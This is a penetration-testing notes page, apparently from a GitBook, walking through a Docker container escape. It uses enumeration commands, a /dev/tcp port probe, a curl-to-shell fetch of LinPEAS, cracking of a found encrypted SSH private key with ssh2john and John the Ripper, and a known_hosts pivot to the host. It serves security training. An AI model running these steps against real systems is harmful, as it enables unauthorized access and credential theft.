---
title: Docker Escape Through SSH Keys | Linux Privilege Escalation
description: >-
  Docker Escape (SSH Keys) notes for Linux privilege escalation, with
  enumeration steps, exploitation examples, and reporting-focused validation.
icon: docker
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Docker Escape Through SSH Keys | Linux Privilege Escalation

## What It Is

Docker escape paths abuse container misconfiguration, mounted host resources, default credentials, reused passwords, or excessive container privileges. The objective is to move from the container context to host-level access. This specific page focuses on **Docker Escape (SSH Keys)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
id
cat /proc/1/cgroup
mount
ls -la /var/run/docker.sock 2>/dev/null
```

## Examples

We are inside a container and use the command to find the host-side container address (192.168.150.1). Then we check if port 22 is open on this machine.

<figure><img src="../../.gitbook/assets/image (1991).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (1997).png" alt=""><figcaption></figcaption></figure>

```bash
echo '' > /dev/tcp/192.168.150.1/22
```

<figure><img src="../../.gitbook/assets/image (1998).png" alt=""><figcaption></figcaption></figure>

### **System Enumeration (**[**LinPEAS**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):**

We use LinPEAS for privilege escalation enumeration:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<figure><img src="../../.gitbook/assets/image (1992).png" alt=""><figcaption></figcaption></figure>

**We find an unexpected tgz folder in the root directory.**

<figure><img src="../../.gitbook/assets/image (1993).png" alt=""><figcaption></figcaption></figure>

```bash
cp /.oldkeys.tgz /tmp/
cd !$
mv .oldkeys.tgz oldkeys.tgz
tar -xf oldkeys.tgz
```

### **Protected Private SSH Key Crack:**

### Private SSH key identification

We identify a pair of OpenSSH public and private SSH keys.

<figure><img src="../../.gitbook/assets/image (1994).png" alt=""><figcaption></figcaption></figure>

### Private key cracking:

* We observe that the private key is encrypted

<figure><img src="../../.gitbook/assets/image (1995).png" alt=""><figcaption></figcaption></figure>

* We use **ssh2john.py** to convert file content into a hash:

```bash
python2.7 /usr/share/john/ssh2john.py id_rsa
```

<figure><img src="../../.gitbook/assets/image (1996).png" alt=""><figcaption></figcaption></figure>

* Then we use John the Ripper to break the hash with a password file.

```bash
john -w:/usr/share/wordlists/rockyou.txt hash
```

<figure><img src="../../.gitbook/assets/image (1999).png" alt=""><figcaption></figcaption></figure>

### Access as root:

We get access to the machine as root.

<figure><img src="../../.gitbook/assets/image (2000).png" alt=""><figcaption></figcaption></figure>

### **Abusing SSH Key Trust to Escape the Container:**

Use the `known_hosts` configuration in the container SSH directory to pivot to another machine, allowing us to connect to the admin user on the host machine.

<figure><img src="../../.gitbook/assets/image (2001).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2002).png" alt=""><figcaption></figcaption></figure>
